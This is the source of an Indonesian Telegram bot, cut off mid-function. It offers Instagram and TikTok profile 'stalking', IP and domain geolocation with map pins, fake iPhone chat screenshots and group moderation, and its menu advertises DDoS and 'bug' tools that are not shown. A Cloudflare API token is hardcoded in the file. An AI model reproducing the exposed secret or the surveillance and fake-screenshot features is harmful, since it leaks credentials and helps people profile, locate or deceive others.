// ==========================
// MODULES
// ==========================
const log = console.log;
const fs = require("fs");

const axios = require("axios");
const chalk = require("chalk");
const dns = require("dns");
const url = require("url");
const Jimp = require("jimp");
const path = require("path");   
const FormData = require("form-data");
const { Telegraf } = require("telegraf");
const https = require("https");
const http = require("http");
const JsConfuser = require("js-confuser");
const CF_API_TOKEN = 'CQ4aK4fwUmH3RbM52vI5myFv-IxTIFTsguvRnGpi'; // Ganti dengan API Token yang benar!
const CF_ZONE_ID = '2d45a678eab00687ebcb1111beffaf2b'; // Zone ID Anda

// ==========================
// CONFIG & LOCAL FILES
// ==========================
const config = require("./config");
let prem = require("./prem"); // array number
const premiumUsers = prem.map(String);

const photo = config.botPhoto;

// ==========================
// TELEGRAM BOT (Bot API)
// ==========================
const TelegramBot = require("node-telegram-bot-api");

const bot = new TelegramBot(config.botToken, {
  polling: {
    interval: 300,
    autoStart: true,
    params: { timeout: 10 }
  }
});

// ==========================
// INIT BOT
// ==========================

// ==========================
// LOG BOT READY
// ==========================
console.clear();

bot.getMe().then((me) => {
  console.log(
    chalk.green(`
███████╗██████╗ ██╗    ██╗██╗███╗   ██╗
██╔════╝██╔══██╗██║    ██║██║████╗  ██║
█████╗  ██████╔╝██║ █╗ ██║██║██╔██╗ ██║
██╔══╝  ██╔══██╗██║███╗██║██║██║╚██╗██║
███████╗██║  ██║╚███╔███╔╝██║██║ ╚████║
╚══════╝╚═╝  ╚═╝ ╚══╝╚══╝ ╚═╝╚═╝  ╚═══╝
`)
  );

  console.log(chalk.greenBright(`🟢 ERWIN BOT CONNECTED`));
  console.log(chalk.cyan(`🤖 Bot aktif sebagai: @${me.username}`));

  console.log(
    chalk.yellow(`
╔══════════════════════════════╗
║ ⚠️  Mohon jangan salah gunakan ⚠️ ║
╚══════════════════════════════╝
`)
  );
}).catch((err) => {
  console.log(chalk.red("❌ Gagal mengambil info bot:"), err.message);
});

// ==========================
// ERROR HANDLER
// ==========================
bot.on("polling_error", (err) => {
  console.log(chalk.red("⚠️ Polling Error:"), err.code);
});

bot.on("error", (err) => {
  console.log(chalk.red("❌ Bot Error:"), err.message);
});
// ================= GITHUB API =================
const GITHUB_API = {
  api: `https://api.github.com/repos/${config.GITHUB.OWNER}/${config.GITHUB.REPO}/contents/${config.GITHUB.FILE}`,
  raw: `https://raw.githubusercontent.com/${config.GITHUB.OWNER}/${config.GITHUB.REPO}/main/${config.GITHUB.FILE}`
};

// ================= CEK TOKEN =================
async function cekToken(botToken) {
  try {
    const res = await axios.get(GITHUB_API.api, {
      headers: {
        Authorization: `token ${config.GITHUB.TOKEN}`,
        Accept: "application/vnd.github.v3+json"
      }
    });

    const decoded = Buffer.from(res.data.content, "base64").toString("utf8");
    const json = JSON.parse(decoded);
    const tokens = (json.tokens || []).map(t => t.trim());

    if (!tokens.includes(botToken)) {
      console.log(`
===================================
⛔ BOT TOKEN TIDAK TERDAFTAR
⚠️ Silakan minta add ke @Winz_oficial terlebih dahulu!
Soalnya kaka, didesain anti rusuh
Tidak boleh salah gunakan
Terima kasih ya kak
===================================
`);
      process.exit(1); // otomatis matikan
    }

    console.log(chalk.green("✅ BOT TOKEN TERDAFTAR"));
  } catch (err) {
    console.log("===================================");
    console.log(chalk.yellow("Yo kak! Add @Winz_oficial dulu 😎"));
    console.log(chalk.green("Semangat terus! 💪"));
    console.log("===================================");
    console.log("Error:", err.response?.status || err.message);
    process.exit(1);
  }
}

// ================= IMPORT =================

// ================= INIT BOT SETELAH CEK TOKEN =================


  // ================= LOG BOT READY =================
  console.clear();
console.log(
  chalk.green(`
███████╗██████╗ ██╗    ██╗██╗███╗   ██╗
██╔════╝██╔══██╗██║    ██║██║████╗  ██║
█████╗  ██████╔╝██║ █╗ ██║██║██╔██╗ ██║
██╔══╝  ██╔══██╗██║███╗██║██║██║╚██╗██║
███████╗██║  ██║╚███╔███╔╝██║██║ ╚████║
╚══════╝╚═╝  ╚═╝ ╚══╝╚══╝ ╚═╝╚═╝  ╚═══╝
`)
);

console.log(chalk.greenBright("🟢 ERWIN BOT CONNECTED"));

console.log(
  chalk.blue(`
╔══════════════════════════════╗
║ ⚠️  Mohon jangan salah gunakan ⚠️ ║
╚══════════════════════════════╝
`)
);

console.log(
  chalk.magenta(`
╔════════════════════════════════════════╗
║ kalau terjadi eror lasung @Winz_ofcial ║
╚════════════════════════════════════════╝
`)
);

// BARU PASANG EVENT
bot.on("polling_error", (err) => {
  console.log("Polling error:", err.code);
});

bot.on("message", (msg) => {
  console.log("Pesan masuk:", msg.text);
});
  // ================= COMMAND /START =================
// ================= START =================
  bot.onText(/\/start/, async (msg) => {
    const chatId = msg.chat.id;

    const name = msg.from.first_name || "User";
    const userId = msg.from.id;
    const username = msg.from.username
      ? `@${msg.from.username}`
      : "Tidak ada";

    const text = `
🔥 <b>WINZ XTR FRAMEWORK</b> 🔥
Halo <b>${name}</b> 👋

╭── ♻️ <b>STATUS AKUN</b>
│👤 Nama: <b>${name}</b>
│🆔 ID: <code>${userId}</code>
│🔗 Username: ${username}
│📢 ᴅᴇᴠᴇʟᴏᴘᴇʀ: @Winz_oficial
╰──────────────
`;

    if (config.botPhoto) {
      await bot.sendPhoto(chatId, config.botPhoto, {
        caption: text,
        parse_mode: "HTML",
        reply_markup: mainKeyboard()
      });
    } else {
      await bot.sendMessage(chatId, text, {
        parse_mode: "HTML",
        reply_markup: mainKeyboard()
      });
    }
  });

function mainKeyboard() {
  return {
    inline_keyboard: [
      [
        {
          text: "❖ ṮỖỖⱠ₴ ⨯ ₳₵₮Ɇ₵ ❖ Ẃł₦Ẕ ❖",
          callback_data: "tools"
        },
        {
          text: "ĐĐỘ₴ ⨯ ₳₵₮Ɇ₵ ❖ Ẃł₦Ẕ ❖",
          callback_data: "merusak_webelegal"
        }
      ],
      [
        {
          text: "❖ ᗅᗪᗪ ᗷᗝƬ ⨯ ₳₵₮Ɇ₵ ❖ Ẃł₦Ẕ ❖",
          callback_data: "add_bot"
        },
        {
          text: "Ɇ₦₵ⱤɎ₱₮ ⨯ ₳₵₮Ɇ₵ ❖ Ẃł₦Ẕ ❖",
          callback_data: "encwimz"
        },
        {
          text: "฿Ʉ₲ ⨯ ₳₵₮Ɇ₵ ❖ Ẃł₦Ẕ ❖",
          callback_data: "prdox"
        }
      ],
      [
        {
          text: "₵Ɽ₳₮Ɇ ₩Ɇ฿ ⨯ ₳₵₮Ɇ₵ ❖ Ẃł₦Ẕ ❖",
          callback_data: "webdus"
        },
        {
          text: "₵ĐɆV ⨯ ₳₵₮Ɇ₵ ❖ Ẃł₦Ẕ ❖",
          url: "https://t.me/Winz_ofcial"
        },
        {
          text: "ⱫØł₦ ₲ⱤɄ₱ ⨯ ₳₵₮Ɇ₵ ❖ Ẃł₦Ẕ ❖",
          url: "https://t.me/otp_whasab"
        }
      ]
    ]
  };
}

// Ambil konfigurasi
// Ambil konfigurasi
const { botPhoto, botName } = require('./config.js');
const version = "1.6.3.8"; // versi terbaru

// Event callback_query
bot.on("callback_query", async (query) => {
  const chatId = query.message.chat.id;
  const data = query.data;

  try {
    // ===== MENU TOOLS =====
    if (data === "tools") {
      // Tutup loading di Telegram
      await bot.answerCallbackQuery(query.id);

      // Teks menu
      const text = `
<pre>📦 PILIH PAKET USER BOT</pre>

<pre>
━━━━━━━━━━━━━━━━━━━━
🤖 ${botName}
━━━━━━━━━━━━━━━━━━━━
dev     : @Winz_oficial
version : ${version}
━━━━━━━━━━━━━━━━━━━━
💡 Keuntungan: banyak lah 
• Full fitur 
• Fast respon
━━━━━━━━━━━━━━━━━━━━
</pre>
`;

      // Kirim foto bot + caption + inline keyboard
      await bot.sendPhoto(chatId, botPhoto, {
        caption: text,
        parse_mode: "HTML",
        reply_markup: {
          inline_keyboard: [
            [{ text: "1 ❖ ṮỖỖⱠ₴ ⨯ ₳₵₮Ɇ₵ ❖ Ẃł₦Ẕ ❖", callback_data: "paket_1bulan" }],
            [{ text: " 2 ❖ ṮỖỖⱠ₴ ⨯ ₳₵₮Ɇ₵ ❖ Ẃł₦Ẕ ❖", callback_data: "paket_2bulan" }]
          ]
        }
      });
    }


// ===== PAKET 1 BULAN =====
if (data === "paket_1bulan") {
await bot.answerCallbackQuery(query.id);

const text = `

<pre>📦 MENU TOOLS WINZ</pre>  <pre>      ━━━━━━━━━━━━━━━━━━━━  🛠 Command tersedia:
━━━━━━━━━━━━━━━━━━━━
/id       → Cek ID mu
/brat     → Sticker
/stalkig  → Stalk Instagram
/stalktiktok → Stalk TikTok
/lacak    → Lacak domain/IP
/bucin    → Bucin fix
/kick     → Reply pesan
/del      → Reply pesan
/winz     → Reply pesan
/unwinz   → Reply pesan
/setdesc  → Contoh jual beli panel murah
/setppgc
/demote
/linkgc
━━━━━━━━━━━━━━━━━━━━
Klik command untuk pakai
</pre>  `;

await bot.sendPhoto(chatId, botPhoto, {
caption: text,
parse_mode: "HTML",
reply_markup: {
                    inline_keyboard: [
                        [
                            { text: "⬅️ Kembali", callback_data: "tools" }
                        ]
                    ]
                }
            });
        }
} catch (err) {
console.error("CALLBACK ERROR:", err);
}

}); // <-- pastikan kurung tutup ini ada

bot.onText(/\/id/, async (msg) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;

  try {
    const username = msg.from.username ? `@${msg.from.username}` : "-";
    const firstName = msg.from.first_name || "-";
    const lastName = msg.from.last_name || "";
    const fullName = `${firstName} ${lastName}`.trim();

    // PP default (bot)
    let photo = "https://files.catbox.moe/z26hmr.jpeg";

    // coba ambil PP user
    try {
      const photos = await bot.getUserProfilePhotos(userId, { limit: 1 });
      if (photos.total_count > 0) {
        photo = photos.photos[0][0].file_id;
      }
    } catch {}

    // teks (TANPA MARKDOWN BIAR AMAN)
    const text =
`📝 INFO DETAIL KAMU
────────────────────
🆔 ID       : ${userId}
👤 Nama     : ${fullName}
💻 Username : ${username}
────────────────────`;

    const replyMarkup = {
      inline_keyboard: [
        [{ text: "chennel", url: "https://t.me/otp_whasab" }]
      ]
    };

    // 1️⃣ kirim foto
    await bot.sendPhoto(chatId, photo);

    // 2️⃣ kirim teks + tombol (ANTI KEPOTONG)
    await bot.sendMessage(chatId, text, {
      reply_markup: replyMarkup
    });

  } catch (err) {
    console.error("CEKID ERROR:", err);
    await bot.sendMessage(chatId, "❌ Terjadi kesalahan saat cek ID.");
  }
});


// ================= COMMAND /stalkig =================
bot.onText(/^\/stalkig(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id; // ID Telegram pengguna
  const username = match[1];  // username IG setelah spasi

  // ===== CEK PREMIUM =====
  try {
    const premiumUsers = require("./prem.js"); // array angka
    if (!premiumUsers.includes(userId)) {
      return bot.sendMessage(
        chatId,
        `<pre>
─────────────────────────────────────
        ❌ AKSES DITOLAK
Kamu belum punya akses premium.
Silakan hubungi owner.
add dlu ke @Winz_ofcial 🙏🙏👈👩‍❤️‍💋‍👩
───────────────────────────────────────
</pre>`,
        { parse_mode: "HTML" }
      );
    }
  } catch (e) {
    console.error("PREMIUM CHECK ERROR:", e);
    return bot.sendMessage(
      chatId,
      `<pre>❌ Terjadi kesalahan internal.\nSilakan coba lagi nanti.</pre>`,
      { parse_mode: "HTML" }
    );
  }

  // ===== CEK INPUT =====
  if (!username) {
    return bot.sendMessage(
      chatId,
      `<pre>⚠️ FORMAT SALAH\nGunakan:\n/stalkig username_ig</pre>`,
      { parse_mode: "HTML" }
    );
  }

  // ===== KIRIM STATUS =====
  await bot.sendMessage(chatId, "⏳ Sedang mengambil data...");

  // ===== PROSES API =====
  try {
    const apiUrl = `https://api.siputzx.my.id/api/stalk/instagram?username=${encodeURIComponent(username)}`;
    const res = await fetch(apiUrl);
    const json = await res.json();

    if (!json.status || !json.data) {
      return bot.sendMessage(
        chatId,
        `<pre>❌ USER TIDAK DITEMUKAN</pre>`,
        { parse_mode: "HTML" }
      );
    }

    const data = json.data;

    // ===== BANGUN CAPTION =====
    const caption = `
✦ INSTAGRAM STALKER ✦

⤷ Nama       : ${data.full_name || "-"}
⤷ Username   : ${data.username}
⤷ Bio        : ${data.biography || "-"}
⤷ Link       : ${data.external_url || "-"}
⤷ Verified   : ${data.is_verified ? "Yes" : "No"}
⤷ Private    : ${data.is_private ? "Yes" : "No"}
⤷ Followers  : ${data.followers_count}
⤷ Following  : ${data.following_count}
⤷ Posts      : ${data.posts_count}

✦ POSTINGAN TERBARU ✦
${data.posts.length ? data.posts[0].caption : "-"}
`;

    // ===== KIRIM FOTO & CAPTION =====
    await bot.sendPhoto(chatId, data.profile_pic_url_hd || data.profile_pic_url, {
      caption,
      parse_mode: "Markdown"
    });

  } catch (err) {
    console.error("STALKIG ERROR:", err);
    bot.sendMessage(
      chatId,
      `<pre>❌ TERJADI KESALAHAN\nCoba lagi nanti.</pre>`,
      { parse_mode: "HTML" }
    );
  }
});

// Handler stalk TikTok
bot.onText(/^\/stalktiktok(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const userId = String(msg.from.id); // pastikan String supaya cocok dengan Prem.js
  const username = match[1]; // username setelah perintah

  // ===== CEK PREMIUM =====
  const premiumUsers = require("./prem.js").map(String);
  if (!premiumUsers.includes(userId)) {
    return bot.sendMessage(
      chatId,
      `<pre>
─────────────────────────────────────
        ❌ AKSES DITOLAK
Kamu belum punya akses premium.
Silakan hubungi owner.
add dlu ke @Winz_ofcial 🙏🙏👈👩‍❤️‍💋‍👩
───────────────────────────────────────
.</pre>`,
      { parse_mode: "HTML" }
    );
  }

  // ===== CEK INPUT =====
  if (!username) {
    return bot.sendMessage(
      chatId,
      `<pre>⚠️ Masukkan username TikTok.\nContoh: /stalktiktok mrbeast</pre>`,
      { parse_mode: "HTML" }
    );
  }

  // Kirim status
  await bot.sendMessage(chatId, "⏳ Sedang mengambil data...");

  try {
    // Panggil API TikTok
    const res = await axios.get(
      `https://api.siputzx.my.id/api/stalk/tiktok?username=${encodeURIComponent(username)}`
    );
    const data = res.data;

    if (!data.status || !data.data) {
      return bot.sendMessage(
        chatId,
        `<pre>❌ User TikTok tidak ditemukan.</pre>`,
        { parse_mode: "HTML" }
      );
    }

    const user = data.data.user;
    const stats = data.data.stats;

    const caption = `
⟢ TikTok Stalk Result
──────────────────────
✦ ID: ${user.id}
✦ Username: ${user.uniqueId}
✦ Nickname: ${user.nickname}
✦ Verified: ${user.verified ? "✅ Yes" : "❌ No"}
✦ Bio: ${user.signature || "-"}
✦ Link: ${user.bioLink?.link || "-"}

⟢ Stats
──────────────────────
✦ Followers: ${stats.followerCount.toLocaleString()}
✦ Following: ${stats.followingCount.toLocaleString()}
✦ Likes: ${stats.heartCount.toLocaleString()}
✦ Videos: ${stats.videoCount.toLocaleString()}
    `.trim();

    // Kirim foto + caption
    await bot.sendPhoto(chatId, user.avatarLarger, {
      caption,
      parse_mode: "Markdown"
    });

  } catch (err) {
    console.error("STALKTIKTOK ERROR:", err);
    await bot.sendMessage(
      chatId,
      `<pre>❌ Gagal mengambil data TikTok.\nCoba lagi nanti.</pre>`,
      { parse_mode: "HTML" }
    );
  }
});

bot.onText(/^\/brat(?: (.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id; 
  const argsRaw = match[1];
  // ===== CEK PREMIUM =====
  const premiumUsers = require("./prem.js"); // pakai angka, jangan convert ke string
  if (!premiumUsers.includes(userId)) {
    return bot.sendMessage(
      chatId,
      `<pre>
─────────────────────────────────────
        ❌ AKSES DITOLAK
Kamu belum punya akses premium.
Silakan hubungi owner.
add dlu ke @Winz_ofcial 🙏🙏👈👩‍❤️‍💋‍👩
───────────────────────────────────────
</pre>`,
      { parse_mode: "HTML" }
    );
  }

  if (!argsRaw) {
    return bot.sendMessage(chatId, 'Format: /brat <teks> [--gif] [--delay=500]');
  }

  try {
    const args = argsRaw.split(' ');

    const textParts = [];
    let isAnimated = false;
    let delay = 500;

    for (let arg of args) {
      if (arg === '--gif') isAnimated = true;
      else if (arg.startsWith('--delay=')) {
        const val = parseInt(arg.split('=')[1]);
        if (!isNaN(val)) delay = val;
      } else {
        textParts.push(arg);
      }
    }

    const text = textParts.join(' ');
    if (!text) {
      return bot.sendMessage(chatId, 'Teks tidak boleh kosong!');
    }

    if (isAnimated && (delay < 100 || delay > 1500)) {
      return bot.sendMessage(chatId, 'Delay harus antara 100–1500 ms.');
    }

    await bot.sendMessage(chatId, '⏳ ᴍᴇᴍʙᴜᴀᴛ sᴛɪᴄᴋᴇʀ ʙʀᴀᴛ...');

    const apiUrl = `https://api.siputzx.my.id/api/m/brat?text=${encodeURIComponent(text)}&isAnimated=${isAnimated}&delay=${delay}`;
    const response = await axios.get(apiUrl, {
      responseType: 'arraybuffer',
    });

    const buffer = Buffer.from(response.data);

    await bot.sendSticker(chatId, buffer);
  } catch (error) {
    console.error('❌ Error brat:', error.message);
    bot.sendMessage(chatId, 'Gagal membuat stiker brat. Coba lagi nanti ya!');
  }
});
bot.onText(/\/iqc(.+)?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id; // <<< HARUS ADA untuk cek premium
  const text = match[1] ? match[1].trim() : '';

  // ===== CEK PREMIUM =====
  const premiumUsers = require("./prem.js"); // pastikan prem.js = [8427342247, 123456789]
  if (!premiumUsers.includes(userId)) {
    return bot.sendMessage(
      chatId,
      `<pre>
─────────────────────────────────────
        ❌ AKSES DITOLAK
Kamu belum punya akses premium.
Silakan hubungi owner.
Add dulu ke @Winz_ofcial 🙏
─────────────────────────────────────
</pre>`,
      { parse_mode: "HTML" }
    );
  }

  // ===== CEK FORMAT INPUT =====
  if (!text) {
    return bot.sendMessage(chatId, '❌ Format Salah: /iqc jam|batre|carrier|pesan\nContoh: /iqc 18:00|40|Indosat|hai hai', {
      reply_to_message_id: msg.message_id
    });
  }

  const parts = text.split('|');
  if (parts.length < 4) {
    return bot.sendMessage(chatId, '❌ Format salah! Gunakan:\n/iqc jam|batre|carrier|pesan\nContoh:\n/iqc 18:00|40|Indosat|hai hai', {
      reply_to_message_id: msg.message_id
    });
  }

  const time = parts[0].trim();
  const battery = parts[1].trim();
  const carrier = parts[2].trim();
  const messageText = parts.slice(3).join('|').trim();

  if (!time || !battery || !carrier || !messageText) {
    return bot.sendMessage(chatId, '⚠️ Pastikan semua field terisi:\n/iqc jam|batre|carrier|pesan', {
      reply_to_message_id: msg.message_id
    });
  }

  // ===== KIRIM STATUS =====
  const waitingMsg = await bot.sendMessage(chatId, '⏳ Sedang memproses...', {
    reply_to_message_id: msg.message_id
  });

  try {
    const url = `https://brat.siputzx.my.id/iphone-quoted?time=${encodeURIComponent(time)}&batteryPercentage=${battery}&carrierName=${encodeURIComponent(carrier)}&messageText=${encodeURIComponent(messageText)}&emojiStyle=apple`;

    const response = await fetch(url);
    if (!response.ok) throw new Error(`API returned status ${response.status}`);

    const arrayBuffer = await response.arrayBuffer();
    const buffer = Buffer.from(arrayBuffer);

    await bot.sendPhoto(chatId, buffer, {
      caption: `✅ *Sukses bang!*`,
      parse_mode: 'Markdown',
      reply_to_message_id: msg.message_id
    });

    await bot.deleteMessage(chatId, waitingMsg.message_id);

  } catch (error) {
    console.error('❌ Error IQC:', error.message);
    await bot.deleteMessage(chatId, waitingMsg.message_id);
    await bot.sendMessage(chatId, '❌ Terjadi kesalahan, coba lagi!', {
      reply_to_message_id: msg.message_id
    });
  }
});
  
  
// Ambil daftar premium users dari Prem.js

// === Fungsi ambil info IP ===
async function getIPInfo(ip) {
  try {
    const res = await fetch(`http://ip-api.com/json/${ip}?fields=status,message,country,regionName,city,district,isp,timezone,lat,lon,query`);
    const data = await res.json();
    if (data.status !== "success") return null;

    let localTime = "";
    try {
      localTime = new Date().toLocaleString("id-ID", { timeZone: data.timezone });
    } catch {
      localTime = "Tidak diketahui";
    }

    return {
      ip: data.query,
      country: data.country,
      region: data.regionName,
      city: data.city,
      district: data.district || "-",
      isp: data.isp,
      timezone: data.timezone,
      localTime,
      lat: data.lat,
      lon: data.lon,
    };
  } catch {
    return null;
  }
}

// === Cek apakah input adalah IP ===
function isIP(input) {
  return /^(25[0-5]|2[0-4]\d|1\d{2}|[1-9]?\d)(\.(25[0-5]|2[0-4]\d|1\d{2}|[1-9]?\d)){3}$/.test(input);
}

// === Command /lacak ===
bot.onText(/^\/lacak(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id; 
  const argsRaw = match[1];
const premiumUsers = require("./prem.js");   // pakai angka, jangan convert ke string
  if (!premiumUsers.includes(userId)) {
    return bot.sendMessage(
      chatId,
      `<pre>
─────────────────────────────────────
        ❌ AKSES DITOLAK
Kamu belum punya akses premium.
Silakan hubungi owner.
add dlu ke @Winz_ofcial 🙏🙏👈👩‍❤️‍💋‍👩
───────────────────────────────────────
</pre>`,
      { parse_mode: "HTML" }
    );
  }
  const input = match[1]?.trim();
  if (!input) {
    return bot.sendMessage(chatId, "⚠️ Format salah!\nGunakan: /lacak <IP target  atau domain/URL>\n\n\nContoh /lacak 174.138.22.167", { reply_to_message_id: msg.message_id });
  }

  await bot.sendMessage(chatId, "⏳ Sedang mengambil data lokasi...", { reply_to_message_id: msg.message_id });

  let targetIP = input;

  // Kalau input bukan IP, coba resolve domain → IP
  if (!isIP(input)) {
    try {
      let hostname = input;
      if (input.startsWith("http://") || input.startsWith("https://")) {
        hostname = new url.URL(input).hostname;
      }
      targetIP = await new Promise((resolve, reject) => {
        dns.lookup(hostname, (err, address) => {
          if (err) reject(err);
          else resolve(address);
        });
      });
    } catch {
      return bot.sendMessage(chatId, "❌ Tidak bisa resolve domain/link itu.", { reply_to_message_id: msg.message_id });
    }
  }

  // Ambil info IP
  const info = await getIPInfo(targetIP);
  if (!info) {
    return bot.sendMessage(chatId, "❌ Gagal mengambil data lokasi.", { reply_to_message_id: msg.message_id });
  }

  // Format pesan balasan
  const message = `
📡 *Hasil Tracking*
🔗 Input: ${input}
🌐 IP: ${info.ip}
🏴 Negara: ${info.country}
🏙️ Provinsi: ${info.region}
🏘️ Kota/Kabupaten: ${info.city}
📍 Kecamatan: ${info.district}
🏢 ISP: ${info.isp}
⏰ Zona Waktu: ${info.timezone}
🕒 Jam Lokal: ${info.localTime}
📌 Maps: https://www.google.com/maps?q=${info.lat},${info.lon}
`;

  // Kirim pesan + lokasi pin
  await bot.sendMessage(chatId, message, { parse_mode: "Markdown", reply_to_message_id: msg.message_id });
  await bot.sendLocation(chatId, info.lat, info.lon);
});

const apikey = "123abc456def789ghi";
const command = "bucin";

// bot = instance dari require('node-telegram-bot-api')
bot.onText(/\/bucin/, async (msg) => {
    const chatId = msg.chat.id;

    try {
        // Panggil API LolHuman
        let result = await fetchJson(`https://api.lolhuman.xyz/api/random/${command}?apikey=${apikey}`);

        // Kirim balasan
        bot.sendMessage(chatId, result.result);
    } catch (err) {
        console.error(err);
        bot.sendMessage(chatId, "❌ Gagal mengambil data dari API.");
    }
});
// Regex valid untuk command /stalkig dengan optional username
bot.onText(/\/kick/, async (msg) => {

  const chatId = msg.chat.id;

  // Harus group
  if (msg.chat.type !== 'supergroup' && msg.chat.type !== 'group') {
    return bot.sendMessage(chatId, "Command ini hanya bisa dipakai di group!");
  }

  try {

    // Ambil admin group
    const chatAdmins = await bot.getChatAdministrators(chatId);

    // Ambil info bot
    const botInfo = await bot.getMe();
    const botId = botInfo.id;

    // Cek bot admin
    const isBotAdmin = chatAdmins.some(admin => admin.user.id === botId);
    if (!isBotAdmin) {
      return bot.sendMessage(chatId, "Bot harus jadi admin dulu!");
    }

    // Cek sender admin
    const senderId = msg.from.id.toString();
    const isAdmin = chatAdmins.some(admin =>
      admin.user.id.toString() === senderId &&
      (admin.status === 'creator' || admin.status === 'administrator')
    );

    if (!isAdmin) {
      return bot.sendMessage(chatId, "Fitur ini hanya untuk admin!");
    }

    // ❗ Ambil target dari reply
    if (!msg.reply_to_message) {
      return bot.sendMessage(chatId, "Reply pesan target lalu ketik /kick");
    }

    const targetUserId = msg.reply_to_message.from.id;

    // Kick user
    await bot.banChatMember(chatId, targetUserId);

    bot.sendMessage(chatId, "✅ User berhasil dikick");

  } catch (err) {
    console.log(err);
    bot.sendMessage(chatId, "❌ Gagal kick user");
  }

});

// ================= DEL MESSAGE =================
bot.onText(/\/del/, async (msg) => {
  const chatId = msg.chat.id;

  // ================= GROUP =================
  if (msg.chat.type === "group" || msg.chat.type === "supergroup") {
    try {
      // Ambil info bot
      const botInfo = await bot.getMe();

      // Ambil admin group
      const admins = await bot.getChatAdministrators(chatId);

      // Cek bot admin
      const isBotAdmin = admins.some(a => a.user.id === botInfo.id);
      if (!isBotAdmin) {
        return bot.sendMessage(chatId, "❌ Bot harus menjadi admin dulu!");
      }

      // Cek sender admin
      const senderId = msg.from.id.toString();
      const isAdmin = admins.some(a =>
        a.user.id.toString() === senderId &&
        (a.status === "creator" || a.status === "administrator")
      );

      if (!isAdmin) {
        return bot.sendMessage(chatId, "❌ Fitur ini hanya untuk admin!");
      }

      // Harus reply pesan
      if (!msg.reply_to_message) {
        return bot.sendMessage(chatId, "⚠️ Reply pesan target lalu ketik untuk hapus pesan  /del");
      }

      // Hapus pesan target
      await bot.deleteMessage(chatId, msg.reply_to_message.message_id);

      // Hapus command /del
      await bot.deleteMessage(chatId, msg.message_id).catch(() => {});

      // Kirim konfirmasi sementara
      const confirm = await bot.sendMessage(chatId, "✅ Pesan berhasil dihapus");

      setTimeout(() => {
        bot.deleteMessage(chatId, confirm.message_id).catch(() => {});
      }, 3000);

    } catch (err) {
      console.error(err);
      bot.sendMessage(chatId, "❌ Gagal menghapus pesan");
    }
  }

  // ================= PRIVATE =================
  else if (msg.chat.type === "private") {
    try {
      await bot.deleteMessage(chatId, msg.message_id).catch(() => {});
    } catch (err) {
      console.error(err);
    }
  }
});
bot.onText(/winz/, async (msg) => {

  const chatId = msg.chat.id;

  // Harus group
  if (msg.chat.type !== 'group' && msg.chat.type !== 'supergroup') {
    return bot.sendMessage(chatId, "Fitur ini hanya untuk group!");
  }

  try {

    // Ambil admin group
    const admins = await bot.getChatAdministrators(chatId);

    // Ambil info bot
    const botInfo = await bot.getMe();

    // Cek bot admin
    const isBotAdmin = admins.some(a => a.user.id === botInfo.id);
    if (!isBotAdmin) {
      return bot.sendMessage(chatId, "Bot harus admin dulu!");
    }

    // Cek sender admin
    const senderId = msg.from.id.toString();
    const isAdmin = admins.some(a =>
      a.user.id.toString() === senderId &&
      (a.status === "creator" || a.status === "administrator")
    );

    if (!isAdmin) {
      return bot.sendMessage(chatId, "Fitur ini hanya untuk admin!");
    }

    // Harus reply pesan
    if (!msg.reply_to_message) {
      return bot.sendMessage(chatId, "Reply pesan target dulu!");
    }

    // Pin pesan
    await bot.pinChatMessage(
      chatId,
      msg.reply_to_message.message_id,
      { disable_notification: true }
    );

    bot.sendMessage(chatId, "✅ Pesan berhasil dipin");

  } catch (err) {
    console.log(err);
    bot.sendMessage(chatId, "❌ Gagal pin pesan");
  }

});

bot.onText(/\/unwinz/, async (msg) => {
  const chatId = msg.chat.id;

  try {
    // Cek harus group
    if (msg.chat.type !== 'group' && msg.chat.type !== 'supergroup') {
      return bot.sendMessage(chatId, '❌ Fitur ini hanya untuk group!');
    }

    // Ambil admin group
    const admins = await bot.getChatAdministrators(chatId);

    // Cek bot admin
    const botInfo = await bot.getMe();
    const botIsAdmin = admins.some(a => a.user.id === botInfo.id);

    if (!botIsAdmin) {
      return bot.sendMessage(chatId, '❌ Bot harus jadi admin dulu!');
    }

    // Cek sender admin
    const senderIsAdmin = admins.some(a => a.user.id === msg.from.id);

    if (!senderIsAdmin) {
      return bot.sendMessage(chatId, '❌ Hanya admin yang bisa pakai command ini!');
    }

    // Unpin pesan
    await bot.unpinChatMessage(chatId);

    return bot.sendMessage(chatId, '✅ Pesan berhasil di unpin');

  } catch (err) {
    console.log(err);
    return bot.sendMessage(chatId, '❌ Gagal unpin pesan');
  }
});
// Bot ini pakai node-telegram-bot-api
bot.onText(/\/setdesc (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const newDesc = match[1].trim(); // ambil text setelah /setdesc

  if (!newDesc) {
    return bot.sendMessage(chatId, '❌ Description tidak boleh kosong');
  }

  try {
    // Pastikan chat group / supergroup
    if (msg.chat.type !== 'group' && msg.chat.type !== 'supergroup') {
      return bot.sendMessage(chatId, '❌ Fitur ini khusus untuk group!');
    }

    // Ambil info bot
    const botInfo = await bot.getMe();

    // Cek bot admin
    const botMember = await bot.getChatMember(chatId, botInfo.id);
    if (!botMember || botMember.status !== 'administrator') {
      return bot.sendMessage(chatId, '❌ Bot harus jadi admin dulu!');
    }

    // Cek user admin
    const admins = await bot.getChatAdministrators(chatId);
    const isAdmin = admins.some(a =>
      a.user.id === userId &&
      (a.status === 'creator' || a.status === 'administrator')
    );

    if (!isAdmin) {
      return bot.sendMessage(chatId, '❌ Fitur ini hanya untuk admin group!');
    }

    // Set description group
    await bot.setChatDescription(chatId, newDesc);

    return bot.sendMessage(chatId, '✅ Description group berhasil diubah');

  } catch (err) {
    console.error(err);
    return bot.sendMessage(chatId, '❌ Gagal ubah description group');
  }
});

bot.onText(/\/setppgc/, async (msg) => {
  const chatId = msg.chat.id;

  try {

    // Harus group
    if (msg.chat.type !== 'group' && msg.chat.type !== 'supergroup') {
      return bot.sendMessage(chatId, "Fitur Ini Khusus Untuk Group!");
    }

    // Ambil admin group
    const admins = await bot.getChatAdministrators(chatId);

    // Ambil info bot
    const botInfo = await bot.getMe();
    const botId = botInfo.id;

    // Cek bot admin
    const isBotAdmin = admins.some(a => a.user.id === botId);
    if (!isBotAdmin) {
      return bot.sendMessage(chatId, "Bot Harus Menjadi Admin Terlebih Dahulu!");
    }

